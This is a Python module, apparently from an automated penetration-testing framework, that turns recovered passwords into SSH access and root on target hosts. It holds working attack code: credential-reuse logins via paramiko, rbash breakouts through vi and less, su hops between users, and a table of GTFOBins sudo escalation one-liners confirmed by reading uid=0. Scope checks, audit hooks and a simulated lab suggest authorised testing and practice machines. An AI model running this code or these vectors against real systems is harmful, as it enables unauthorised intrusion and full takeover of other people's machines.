"""SSH foothold + privilege escalation — turning credentials into access.

Slices 2 and 3 of the exploitation capability. Given credentials the credential
phase recovered and an SSH service recon mapped, this authenticates
(scope-bound, attack-tier), confirms a shell, and runs a *bounded* enumeration
and privilege-escalation sequence:

  * log in over SSH with each known credential,
  * neutralise a restricted shell (rbash) by running through `bash -c`,
  * read `id` / `uname` / `sudo -l`,
  * if the current user can't escalate, `su` to another user whose password we
    already hold and try again (the classic tom -> jerry hop),
  * for any NOPASSWD sudo binary, run the known GTFOBins vector and confirm
    root by reading `uid=0` back.

It is deliberately bounded. The command set is fixed — a short list of
read-only enumeration commands plus a small table of well-known privesc
one-liners — never an arbitrary model-chosen command. Every host is
scope-checked before a connection is opened, every command is audited by the
caller, and nothing destructive is run. On success it reports an `access`
finding (the real foothold) and, if it reaches uid 0, a root `access` finding.

Real SSH needs paramiko; without it the phase degrades to a note rather than
failing the run. In dry-run everything is modelled against the lab.
"""
from __future__ import annotations

import re
import time
from dataclasses import dataclass, field
from typing import Callable, Dict, List, Optional, Protocol, Tuple

from .types import Finding

_UID0 = re.compile(r"uid=0\(root\)")

# Known NOPASSWD-sudo privilege-escalation vectors (GTFOBins). Each runs `id`
# as root so success can be confirmed by reading uid=0 back — no shell is left
# open, nothing is modified. "exec" vectors run non-interactively; "pager"
# vectors drop into a pager and escape to a command with `!`.
#   kind, payload, escape
GTFO: Dict[str, Tuple[str, str, str]] = {
    "git":     ("pager", "git -p help config", "!id"),
    "less":    ("pager", "less /etc/profile", "!id"),
    "man":     ("pager", "man man", "!id"),
    "vi":      ("exec", "vi -c ':!id' -c ':q' /dev/null", ""),
    "vim":     ("exec", "vim -c ':!id' -c ':q' /dev/null", ""),
    "find":    ("exec", "find /etc/hostname -exec id ;", ""),
    "awk":     ("exec", "awk 'BEGIN{system(\"id\")}'", ""),
    "env":     ("exec", "env id", ""),
    "python":  ("exec", "python -c 'import os;os.system(\"id\")'", ""),
    "python3": ("exec", "python3 -c 'import os;os.system(\"id\")'", ""),
}


# --- recon inputs ----------------------------------------------------------

def ssh_services(findings: List[Finding]) -> List[Tuple[str, int]]:
    """(host, port) for every SSH service recon fingerprinted (service kind with
    an ssh/openssh label)."""
    out: List[Tuple[str, int]] = []
    for f in findings:
        if f.kind != "service":
            continue
        d = f.data or {}
        svc = f"{d.get('service', '')} {d.get('version', '')}".lower()
        port = d.get("port")
        host = f.parent_target or (f.target.split(":")[0] if f.target else "")
        if isinstance(port, int) and host and ("ssh" in svc or "openssh" in svc):
            if (host, port) not in out:
                out.append((host, port))
    return out


# ports whose nmap name-guess means "nothing web/known here" — worth a banner
# check for SSH on a non-standard port (DC-2 runs SSH on 7744, which nmap labels
# "raqmon-pdu" from its port-number table)
_NON_SSH_PORTS = {80, 443, 8080, 8443, 8000, 25, 110, 143, 3306, 5432, 53}


def ssh_candidate_ports(findings: List[Finding]) -> List[Tuple[str, int]]:
    """Open ports that MIGHT be SSH but weren't version-detected as such — bare
    `port` findings on non-web ports. Confirmed later by a banner grab."""
    out: List[Tuple[str, int]] = []
    known = set(ssh_services(findings))
    for f in findings:
        if f.kind not in ("port", "service"):
            continue
        d = f.data or {}
        port = d.get("port")
        host = f.parent_target or (f.target.split(":")[0] if f.target else "")
        if (isinstance(port, int) and host and port not in _NON_SSH_PORTS
                and (host, port) not in known and (host, port) not in out):
            out.append((host, port))
    return out


def banner_is_ssh(host: str, port: int, timeout: float = 4.0) -> bool:
    """Confirm SSH by reading the service banner (it starts with 'SSH-')."""
    import socket
    try:
        with socket.create_connection((host, port), timeout=timeout) as s:
            s.settimeout(timeout)
            return s.recv(32).startswith(b"SSH-")
    except Exception:
        return False


def creds_from_findings(findings: List[Finding]) -> List[Tuple[str, str]]:
    """(user, password) pairs the credential phase recovered (any service —
    people reuse passwords, which is exactly what makes this work)."""
    out: List[Tuple[str, str]] = []
    for f in findings:
        if f.kind == "credential":
            u = (f.data or {}).get("username")
            p = (f.data or {}).get("password")
            if u is not None and p is not None and (u, p) not in out:
                out.append((str(u), str(p)))
    return out


# --- shell abstraction (real paramiko | simulated) -------------------------

class Shell(Protocol):
    user: str
    def run(self, cmd: str) -> str: ...
    def run_pager(self, launch: str, escape: str) -> str: ...
    def su(self, user: str, password: str) -> bool: ...
    def close(self) -> None: ...


@dataclass
class Escalation:
    user: str
    vector: str          # e.g. "sudo git (GTFOBins pager escape)"
    proof: str           # the `id` line showing uid=0


def _sudo_binaries(sudo_l: str) -> Tuple[bool, List[str]]:
    """Parse `sudo -l`: (full_sudo, [NOPASSWD binaries]).

    full_sudo is True for an unrestricted `(ALL : ALL) ALL` grant; the binary
    list is the basenames of specific NOPASSWD commands."""
    full = bool(re.search(r"\(ALL(\s*:\s*ALL)?\)\s+(NOPASSWD:\s*)?ALL", sudo_l))
    bins: List[str] = []
    for m in re.finditer(r"NOPASSWD:\s*(\S+)", sudo_l):
        path = m.group(1)
        if path.upper() != "ALL":
            bins.append(path.rsplit("/", 1)[-1])
    return full, bins


def try_privesc(sh: Shell, audit: Optional[Callable[[str, str], None]] = None
                ) -> Optional[Escalation]:
    """Read `sudo -l` for the current shell user and attempt a known vector."""
    # strictly non-interactive: `sudo -l` on a user who isn't NOPASSWD prompts
    # for their password and BLOCKS on the PTY, swallowing whatever we send next
    # (e.g. the `su` hop) as the password and desyncing the channel. `sudo -n`
    # never prompts — it lists NOPASSWD entries or fails cleanly.
    sudo_l = sh.run("sudo -n -l 2>&1")
    if audit:
        audit(sh.user, "sudo -n -l")
    full, bins = _sudo_binaries(sudo_l)
    if full:
        out = sh.run("sudo -n id")
        if _UID0.search(out):
            return Escalation(sh.user, "sudo ALL (NOPASSWD)", out.strip()[:200])
    for b in bins:
        vec = GTFO.get(b)
        if vec is None:
            continue
        kind, payload, escape = vec
        # -n on the vector too, so a non-NOPASSWD binary can't hang on a prompt
        if kind == "pager":
            out = sh.run_pager("sudo -n " + payload, escape)
        else:
            out = sh.run("sudo -n " + payload)
        if audit:
            audit(sh.user, f"sudo {b} (privesc attempt)")
        if _UID0.search(out):
            return Escalation(sh.user, f"sudo {b} (GTFOBins)", out.strip()[:200])
    return None


def exploit_host(host: str, port: int, creds: List[Tuple[str, str]],
                 connect: Callable[[str, int, str, str], Optional[Shell]],
                 audit: Optional[Callable[[str, str], None]] = None
                 ) -> List[Finding]:
    """Log in with each credential, enumerate, and try to escalate to root.

    Returns an `access` finding for the foothold and, if reached, root."""
    out: List[Finding] = []
    cred_map = dict(creds)
    for user, pw in creds:
        sh = connect(host, port, user, pw)
        if sh is None:
            continue
        whoami = sh.run("id")
        if audit:
            audit(user, "id")
        restricted = getattr(sh, "restricted", None)
        escaped = getattr(sh, "escaped", None)
        if restricted is None:                       # simulated shell
            restricted = "rbash" in (sh.run("echo $0") or "").lower()
            escaped = restricted                     # sim models a clean escape
        note = ""
        if restricted:
            note = (" (restricted shell escaped)" if escaped
                    else " (RESTRICTED shell — breakout failed)")
        out.append(Finding(
            "access", f"{host}:{port} [{user}]",
            f"[HIGH] SSH foothold as {user}@{host}" + note,
            {"service": "ssh", "host": host, "port": port, "user": user,
             "severity": "high", "restricted_shell": bool(restricted),
             "shell_escaped": bool(escaped),
             "evidence": [whoami.strip()[:200]], "validated": True},
            parent_target=host))

        esc = try_privesc(sh, audit)
        # if the login user can't escalate, hop to another user we hold creds
        # for (tom -> jerry) and try from there
        if esc is None:
            for other, opw in cred_map.items():
                if other == user:
                    continue
                if sh.su(other, opw):
                    if audit:
                        audit(user, f"su {other}")
                    esc = try_privesc(sh, audit)
                    if esc is not None:
                        break
        if esc is not None:
            out.append(Finding(
                "access", f"{host}:{port} [root]",
                f"[CRITICAL] Root on {host} via {esc.vector}"
                + (f" (as {esc.user}" + (f", hopped from {user}"
                   if esc.user != user else "") + ")"),
                {"service": "ssh", "host": host, "port": port, "user": "root",
                 "severity": "critical", "via_user": esc.user,
                 "login_user": user, "vector": esc.vector,
                 "evidence": [esc.proof], "validated": True},
                parent_target=host))
            sh.close()
            return out               # rooted — stop
        sh.close()
    return out


def run_foothold(findings: List[Finding],
                 connect: Callable[[str, int, str, str], Optional[Shell]],
                 scope_ok: Optional[Callable[[str], bool]] = None,
                 audit: Optional[Callable[[str, str], None]] = None,
                 confirm_ssh: Optional[Callable[[str, int], bool]] = None
                 ) -> List[Finding]:
    """Top level: for each SSH service, try the known creds -> access findings.

    Targets are the fingerprinted SSH services plus, when `confirm_ssh` is
    given, any open port whose banner proves SSH — so a non-standard SSH port
    that recon labelled as something else is still picked up."""
    creds = creds_from_findings(findings)
    if not creds:
        return []
    targets: List[Tuple[str, int]] = list(ssh_services(findings))
    if confirm_ssh is not None:
        for host, port in ssh_candidate_ports(findings):
            if (host, port) not in targets and confirm_ssh(host, port):
                targets.append((host, port))
    out: List[Finding] = []
    rooted_hosts = set()
    for host, port in targets:
        if host in rooted_hosts:
            continue
        if scope_ok is not None and not scope_ok(host):
            continue
        res = exploit_host(host, port, creds, connect, audit)
        out.extend(res)
        if any(f.data.get("user") == "root" for f in res):
            rooted_hosts.add(host)
    return out


# --- real connector (paramiko) ---------------------------------------------

class _ParamikoShell:
    """A real SSH shell over one persistent PTY.

    Everything runs on a single interactive channel so state persists — crucially
    the `su` user-switch, whose elevated shell must carry into the privesc that
    follows. Commands complete on a sentinel echo rather than a fixed sleep, and
    `su`/pager steps wait for the actual prompt (`Password:`, the pager) instead
    of guessing with timers — the fragile part of interactive post-exploitation.
    On first use it detects a restricted shell (rbash) and escapes to a plain
    bash with a full PATH, so later commands aren't blocked."""

    def __init__(self, client, user: str, timeout: float):
        self._c = client
        self.user = user
        self._timeout = timeout
        self._chan = None
        self._seq = 0
        self.restricted = False
        self.escaped = False

    # -- low-level channel helpers -----------------------------------------
    def _drain(self) -> str:
        ch = self._chan
        buf = ""
        time.sleep(0.1)
        while ch is not None and ch.recv_ready():
            try:
                buf += ch.recv(65535).decode("utf-8", "replace")
            except Exception:
                break
        return buf

    def _read_until(self, needle: str, timeout: float) -> str:
        ch = self._chan
        buf = ""
        deadline = time.time() + timeout
        while time.time() < deadline:
            if ch.recv_ready():
                try:
                    buf += ch.recv(65535).decode("utf-8", "replace")
                except Exception:
                    break
                if needle in buf:
                    break
            else:
                time.sleep(0.05)
        return buf

    def _still_restricted(self, ch) -> bool:
        """True while the shell refuses an absolute-path command — the tell-tale
        of rbash, which blocks command names containing '/'. A trailing sentinel
        echo (an unrestricted builtin) always runs, so we read past the command
        echo to the real result instead of stopping at the typed line."""
        self._seq += 1
        tag = "HAN_FREE_%d" % self._seq
        done = "HAN_DONE_%d" % self._seq
        ch.send("/bin/echo " + tag + " ; echo " + done + "\n")
        out = self._read_until(done, min(self._timeout, 5))
        low = out.lower()
        if "restricted" in low or "not found" in low:
            return True
        # a free shell prints the tag on its own output line in ADDITION to the
        # PTY's echo of the typed command (>=2); rbash only echoes the command
        return out.count(tag) < 2

    def _escape_restricted(self, ch) -> bool:
        """Break out of rbash through an interactive program it still permits.
        rbash forbids `exec`, PATH edits and '/'-qualified command names, so
        `exec bash` cannot work — but an editor or pager can spawn an
        unrestricted shell. Returns True once an absolute-path command runs."""
        # 1) vi/vim: ':set shell=/bin/bash' then ':shell' spawns a plain bash
        for editor in ("vi", "vim"):
            ch.send(editor + "\n")
            time.sleep(0.8)
            self._drain()
            ch.send("\x1b:set shell=/bin/bash\r")
            time.sleep(0.3)
            ch.send("\x1b:shell\r")
            time.sleep(0.8)
            self._drain()
            if not self._still_restricted(ch):
                return True
            # not freed — leave the editor cleanly before the next attempt
            ch.send("\x1b:q!\r")
            time.sleep(0.3)
            self._drain()
        # 2) less: '!' runs a shell from inside the pager
        ch.send("less /etc/profile\n")
        time.sleep(0.8)
        self._drain()
        ch.send("!/bin/bash\r")
        time.sleep(0.6)
        self._drain()
        if not self._still_restricted(ch):
            return True
        ch.send("q\n")                      # leave the pager if it didn't work
        time.sleep(0.2)
        self._drain()
        return False

    def _pty(self):
        if self._chan is None:
            ch = self._c.invoke_shell(width=220, height=50)
            ch.settimeout(self._timeout)
            self._chan = ch
            time.sleep(0.8)
            banner = self._drain()
            # detect a restricted shell before escaping it
            ch.send('echo "shell=$0 $SHELL"\n')
            probe = self._read_until("shell=", min(self._timeout, 6))
            self.restricted = "rbash" in (banner + probe).lower()
            self.escaped = not self.restricted
            # free a restricted login shell so later commands (sudo -l, su, the
            # privesc vector) aren't blocked. Confirm with an absolute-path probe
            # rather than trusting a single escape trick.
            if self.restricted:
                self.escaped = self._escape_restricted(ch)
            # restore a full PATH: harmless on an already-free shell, and needed
            # after a vi/less breakout drops into a bare bash
            ch.send("export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:"
                    "/usr/bin:/sbin:/bin 2>/dev/null\n")
            time.sleep(0.2)
            self._drain()
        return self._chan

    def _clean(self, buf: str, marker: str) -> str:
        return "\n".join(l for l in buf.splitlines() if marker not in l)

    # -- Shell protocol -----------------------------------------------------
    def run(self, cmd: str) -> str:
        """Run a command on the persistent shell; returns its output. Completion
        is detected by a unique sentinel echo, not a timer."""
        try:
            ch = self._pty()
            self._seq += 1
            marker = "__HAN_%d__" % self._seq
            ch.send(cmd + " ; echo " + marker + "\n")
            buf = self._read_until(marker, self._timeout)
            return self._clean(buf, marker)
        except Exception as e:                       # pragma: no cover
            return f"[ssh-error] {e}"

    def run_pager(self, launch: str, escape: str) -> str:
        """Open a pager-style command and escape to `escape` (e.g. !id). Reads
        until the escaped command's output (uid=) appears, then quits the pager."""
        try:
            ch = self._pty()
            ch.send(launch + "\n")
            time.sleep(0.8)
            self._drain()                       # let the pager paint
            ch.send(escape + "\n")              # !id -> runs id as root
            out = self._read_until("uid=", min(self._timeout, 8))
            ch.send("q\n")                      # leave the pager
            time.sleep(0.2)
            self._drain()
            return out
        except Exception as e:                       # pragma: no cover
            return f"[ssh-error] {e}"

    def su(self, user: str, password: str) -> bool:
        """`su` to another user, waiting for the password prompt before sending
        the password. On success the shell stays as that user."""
        try:
            ch = self._pty()
            ch.send("su " + user + "\n")
            # wait for 'Password:' / 'password:' rather than a fixed sleep
            self._read_until("assword", min(self._timeout, 8))
            ch.send(password + "\n")
            time.sleep(0.5)
            self._drain()
            who = self.run("id")
            if ("(" + user + ")") in who or (user in who and "uid=" in who):
                self.user = user
                return True
            return False
        except Exception:                            # pragma: no cover
            return False

    def close(self) -> None:
        try:
            if self._chan is not None:
                self._chan.close()
            self._c.close()
        except Exception:                            # pragma: no cover
            pass


def make_connector(timeout: float = 8.0
                   ) -> Callable[[str, int, str, str], Optional[Shell]]:
    """A paramiko-backed connector, or one that yields a clear note if paramiko
    isn't installed (so the run degrades instead of crashing)."""
    try:
        import paramiko
    except Exception:
        return _no_paramiko

    def connect(host: str, port: int, user: str, pw: str) -> Optional[Shell]:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        try:
            client.connect(host, port=port, username=user, password=pw,
                           timeout=timeout, allow_agent=False, look_for_keys=False,
                           banner_timeout=timeout)
            return _ParamikoShell(client, user, timeout)
        except Exception:
            try:
                client.close()
            except Exception:
                pass
            return None
    return connect


_PARAMIKO_MISSING = object()


def _no_paramiko(host, port, user, pw):
    return _PARAMIKO_MISSING   # sentinel the orchestrator turns into a note


# --- simulated connector (dry-run / tests) ---------------------------------

@dataclass
class _SimShell:
    box: object
    user: str
    _sued: Dict[str, str] = field(default_factory=dict)

    def run(self, cmd: str) -> str:
        c = cmd.strip()
        if c == "id":
            return f"uid=1000({self.user}) gid=1000({self.user}) groups=1000({self.user})"
        if c.startswith("echo $0"):
            return "rbash" if self.user in getattr(self.box, "ssh_rbash_users", []) \
                else "bash"
        if "sudo" in c and ("-l" in c):
            b = getattr(self.box, "sudo_privesc", {}).get(self.user)
            return f"(root) NOPASSWD: /usr/bin/{b}" if b else \
                f"Sorry, user {self.user} may not run sudo."
        if c.startswith("sudo -n id"):
            return "uid=0(root)" if getattr(self.box, "sudo_privesc", {}).get(
                self.user) == "ALL" else "a password is required"
        if c.startswith("sudo "):
            return self._privesc_output(c)
        return ""

    def run_pager(self, launch: str, escape: str) -> str:
        return self._privesc_output(launch)

    def _privesc_output(self, cmd: str) -> str:
        want = getattr(self.box, "sudo_privesc", {}).get(self.user)
        if want and want in cmd:
            return "uid=0(root) gid=0(root) groups=0(root)"
        return f"{self.user} is not allowed to run that"

    def su(self, user: str, password: str) -> bool:
        if getattr(self.box, "su_map", {}).get(user) == password:
            self.user = user
            return True
        return False

    def close(self) -> None:
        pass


def sim_connect(host: str, port: int, user: str, pw: str) -> Optional[Shell]:
    from .lab import resolve_box
    box = resolve_box([host])
    if box is None:
        return None
    if getattr(box, "ssh_logins", {}).get(user) != pw:
        return None
    if port and getattr(box, "ssh_port", None) and box.ssh_port != port:
        return None
    return _SimShell(box, user)
